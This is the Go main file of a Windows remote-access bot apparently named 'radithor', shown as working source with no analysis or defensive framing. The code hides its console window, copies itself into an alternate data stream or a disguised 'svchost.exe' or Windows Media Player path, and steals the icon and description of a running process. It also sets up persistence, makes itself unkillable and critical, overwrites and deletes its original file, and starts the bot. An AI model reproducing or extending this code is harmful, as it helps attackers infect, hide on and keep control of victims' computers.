package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"shared"
	"shared/config"
	"shared/patch"

	"radithor/bot"
	"radithor/core"
	"radithor/core/core_funcs"
	"radithor/core/lockdown"
	"radithor/core/persistence"
	"radithor/funcs"
	"radithor/store"
	"radithor/utils"

	"github.com/horobimasu/gotils"
	"github.com/horobimasu/windowsx"
	"golang.org/x/sys/windows"
)

const (
	_ARGS_IDX_EXEC_PATH      int = 0
	_ARGS_IDX_PATH_TO_DELETE int = 1
	_ARGS_IDX_PID_TO_KILL    int = 2
)

const (
	_OLD_FILE_DELETE_MAX_TRIES uint = 10
	_OLD_FILE_CORRUPT_PASSES   uint = 3
)

func main() {
	store.InitState()

	err := initConfig()
	if err != nil {
		core.LogError("[main] failed to init config - %v", err)
		os.Exit(0)
	}

	err = core.CreateMutex()
	if err != nil {
		core.LogError("[main] mutex active")
		os.Exit(0)
	}

	argc, argv := len(os.Args), os.Args
	core.LogInfo("[main] all args (%d): %v", argc, argv)

	go func() {
		window := windowsx.GetConsoleWindow()
		if window != 0 {
			windowsx.ShowWindow(window, windows.SW_HIDE)
		}
	}()

	switch argc {
	case 1: // exec path
		savedState, err := gotils.DeserializeStruct[patch.SavedState](patch.RawSavedState)
		if err != nil {
			core.LogError("[main] failed to deserialize saved state - %v", err)
			os.Exit(0)
		}

		if savedState.InitDone {
			start(savedState)
			return
		}

		setup(savedState)

	case 3: // exec path + old rad file path + initial rad pid
		firstStart(argv)

	default:
		core.LogError("[main] unexpected args: (%d), %v", argc, argv)
		core_funcs.Wipe(false)
	}
}

func setup(savedState patch.SavedState) {
	core.LogInfo("[setup] reached!")

	if config.GetConfigAny[bool](store.REQUIRE_ADMIN) && !store.IsElevated {
		funcs.ElevateWithConfig()
	}

	useRandomDir := config.GetConfigAny[bool](store.RANDOMIZE_DIRECTORY)
	useCustomDir := config.GetConfigAny[bool](store.USE_CUSTOM_DIRECTORY)
	customeDirPath := config.GetConfigString(store.CUSTOM_DIRECTORY_PATH)

	useRandomName := config.GetConfigAny[bool](store.RANDOMIZE_NAME)
	useCustomName := config.GetConfigAny[bool](store.USE_CUSTOM_NAME)
	customName := config.GetConfigString(store.CUSTOM_NAME)

	useAds := config.GetConfigAny[bool](store.USE_ALTERNATE_DATA_STREAM)
	adsPath := config.GetConfigString(store.CUSTOM_ALTERNATE_DATA_STREAM)

	var newDirPath string
	var newFileName string
	var newInstallPath string
	var installedToAds bool
	var useRandomNameProcPid uint32

	if useAds {
		if adsPath == "" || !strings.Contains(adsPath, ":") {
			var adsBasePath string

			if store.IsElevated {
				adsBasePath = "%SYSTEMROOT%"
			} else {
				adsBasePath = "%USERPROFILE%\\AppData"
			}

			newFileName = fmt.Sprintf("%s:com.dropbox.ignored", adsBasePath)
		} else {
			newFileName = adsPath
		}

		installedToAds = true
	}

	if !installedToAds {
		if useRandomDir {
			var err error

			newDirPath, err = utils.GetRandomDir("~", 4, 20, []string{"!cache", "!log", "!bin", "!db"})
			if err != nil {
				core.LogWarning("[setup] failed to get random dir - %v", err)

				if store.IsElevated {
					newDirPath = "%PROGRAMFILES%\\Windows Media Player"
				} else {
					newDirPath = "%USERPROFILE%\\Music"
				}
			}
		} else if useCustomDir {
			newDirPath = customeDirPath
		} else {
			if store.IsElevated {
				newDirPath = "%PROGRAMFILES%\\Windows Media Player"
			} else {
				newDirPath = "%USERPROFILE%\\Music"
			}
		}

		if useRandomName {
			randomProc, err := utils.GetRandomRunningProc()
			if err != nil {
				core.LogWarning("[setup] failed to get random name - %v", err)
				newFileName = "svchost.exe"
			} else {
				newFileName = randomProc.Name
			}

			useRandomNameProcPid = randomProc.Pid
		} else if useCustomName {
			newFileName = customName
		} else {
			newFileName = "svchost.exe"
		}

		newDirPath = gotils.ExpandPath(newDirPath)
		newInstallPath = filepath.Join(newDirPath, newFileName)
		newInstallPath = filepath.Clean(newInstallPath)
	} else {
		newInstallPath = gotils.ExpandPath(newFileName)
	}

	core.LogInfo("[setup] new install path: %s", newInstallPath)

	err := utils.CopyFile(store.ExecPath, newInstallPath)
	if err != nil {
		core.LogError("[setup] failed to copy file to new install path (%s) - %v", newInstallPath, err)
		os.Exit(0)
	}

	if config.GetConfigAny[bool](store.HIDE_RADITHOR_FILE) {
		windows.SetFileAttributes(
			windows.StringToUTF16Ptr(newInstallPath),
			windows.FILE_ATTRIBUTE_HIDDEN|windows.FILE_ATTRIBUTE_SYSTEM,
		)
	}

	if useRandomNameProcPid != 0 {
		randomProcPath, err := utils.GetProcFullPathFromPid(useRandomNameProcPid)
		if err != nil {
			core.LogWarning("[setup] failed to get path of random proc - %v", err)
			goto afterImpersonateRandomProc
		}

		core.LogInfo("[setup] impersonating random proc: %s", randomProcPath)

		err = funcs.SetExeFileFileIconFromExeFile(newInstallPath, randomProcPath)
		if err != nil {
			core.LogWarning("[setup] failed to change icon - %v", err)
		}

		err = funcs.SetExeFileFileDescriptionFromExeFile(newInstallPath, randomProcPath)
		if err != nil {
			core.LogWarning("[setup] failed to change description - %v", err)
		}
	}

afterImpersonateRandomProc:
	savedState.InitDone = true

	if config.GetConfigAny[bool](store.AGGRESSIVE_LAUNCH_CHECKS) {
		savedState.DeviceFingerprint = core_funcs.GenerateFingerprint()
	}

	newSavedState, err := gotils.SerializeStruct(savedState)
	if err != nil {
		core.LogError("[setup] failed to serialize saved state - %v", err)
		os.Exit(0)
	}

	err = gotils.ReplaceFileBytesFromLeading(newInstallPath, savedState.Fingerprint[:], newSavedState)
	if err != nil {
		core.LogError("[setup] failed to patch new file - %v", err)
		os.Exit(0)
	}

	persistence.InstallForAds = installedToAds
	persistence.Persist(newInstallPath)

	err = core.RemoveMutex()
	if err != nil {
		core.LogWarning("[setup] failed to remove mutex - %v", err)
	}

	core.LogInfo(
		"[setup] launching new file... %q [%q %d]",
		newInstallPath,
		store.ExecPath,
		os.Getpid(),
	)

	err = gotils.RunProgram(newInstallPath, store.ExecPath, strconv.Itoa(os.Getpid()))
	if err != nil {
		core.LogWarning("[setup] failed to run new file - %v", err)
	}
}

func start(savedState patch.SavedState) {
	core.LogInfo("[start] reached!")

	if !checkCanLaunch(savedState) {
		core.LogError("[start] failed checkCanLaunch")
		os.Exit(0)
	}

	err := core.LoadPersistentConfig()
	if err != nil {
		core.LogWarning("[start] failed to load persistent config - %v", err)
	}

	if config.GetConfigAny[bool](store.PROTECT_RADITHOR_FILE) {
		err = funcs.DenyTerminate(true)
		if err != nil {
			core.LogWarning("[start] failed to deny termination - %v", err)
		}

		err = funcs.SetCritical(true)
		if err != nil {
			core.LogWarning("[start] failed to set process as critical - %v", err)
		}
	}

	if core.PersistentConfig.WasInPanicMode {
		err = lockdown.EnablePanicMode()
		if err != nil {
			core.LogWarning("[start] failed to enable panic mode - %v", err)
		}
	}

	bot.StartBot()
}

func firstStart(argv []string) {
	core.LogInfo("[firstStart] reached!")

	oldProcPid, err := strconv.ParseUint(argv[_ARGS_IDX_PID_TO_KILL], 10, 32)
	if err != nil {
		core.LogError("[firstStart] failed to parse old proc pid - %v", err)
		os.Exit(0)
	}

	err = funcs.TerminateProc(uint32(oldProcPid))
	if err != nil {
		core.LogWarning("[firstStart] failed to kill old proc - %v", err)
	} else {
		core.LogInfo("[firstStart] killed old proc (%d)", oldProcPid)
	}

	time.Sleep(500 * time.Millisecond)

	oldFilePath := argv[_ARGS_IDX_PATH_TO_DELETE]

	info, err := os.Stat(oldFilePath)
	if err != nil || info.IsDir() {
		core.LogError("[firstStart] path to delete is a dir or stat return error - %v", err)
		os.Exit(0)
	}

	for i := range _OLD_FILE_DELETE_MAX_TRIES {
		if i == _OLD_FILE_DELETE_MAX_TRIES-1 {
			core.LogWarning("failed to delete old file")
		}

		err = utils.CorruptFile(oldFilePath, _OLD_FILE_CORRUPT_PASSES)
		if err != nil {
			time.Sleep(500 * time.Millisecond)
			continue
		}

		core.LogInfo("[firstStart] corrupted old file with %d passes on %d try", _OLD_FILE_CORRUPT_PASSES, i+1)

		err = os.Remove(oldFilePath)
		if err != nil {
			time.Sleep(500 * time.Millisecond)
			continue
		}

		core.LogInfo("[firstStart] deleted old file on %d try", i+1)
		break
	}

	err = core.LoadPersistentConfig()
	if err != nil {
		core.LogWarning("[firstStart] failed to load persistent config - %v", err)
	}

	if config.GetConfigAny[bool](store.INSTANT_PANIC_MODE) {
		panicModeErr := lockdown.EnablePanicMode()
		if panicModeErr != nil {
			core.LogWarning("[firstStart] failed to enable panic mode - %v", err)
		}

		core.PersistentConfig.WasInPanicMode = panicModeErr == nil
		core.SavePersistenConfig()
	}

	// since for some reason utils.CopyFile() donst delete it
	go func() {
		if !store.DEBUG_MODE_ENABLED {
			return
		}

		core.LogInfo("[firstStart] clearing old disk files from host: %s", argv[_ARGS_IDX_PATH_TO_DELETE])

		files, err := core.GetAllDiskFiles(argv[_ARGS_IDX_PATH_TO_DELETE])
		if err != nil {
			core.LogWarning("[firstStart] failed to get created disk files - %v", err)
			return
		}

		for _, file := range files {
			err = os.Remove(file.Path)
			if err == nil {
				continue
			}

			core.LogWarning("[firstStart] failed to remove %q file - %v", file.Name, err)
		}
	}()

	bot.StartBot()
}

func checkCanLaunch(savedState patch.SavedState) bool {
	if !config.GetConfigAny[bool](store.AGGRESSIVE_LAUNCH_CHECKS) {
		return true
	}

	return core_funcs.GenerateFingerprint() == savedState.DeviceFingerprint
}

func initConfig() error {
	encryptionKeys, err := gotils.DeserializeStruct[patch.EncryptionKeys](patch.RawEncryptionKeys)
	if err != nil {
		return err
	}

	decryptedConfigData, err := config.GetAndDecryptConfig(
		store.ExecPath,
		shared.RADITHOR_CONFIG_PE_SECTION_NAME,
		encryptionKeys.ConfigKey[:],
	)

	err = config.RegisterConfig(decryptedConfigData)
	if err != nil {
		return err
	}

	store.DiskFileDataEncryptionKey = encryptionKeys.DiskFilesKey
	store.IsDiskFileDataEncryptionKeySet = true

	return nil
}
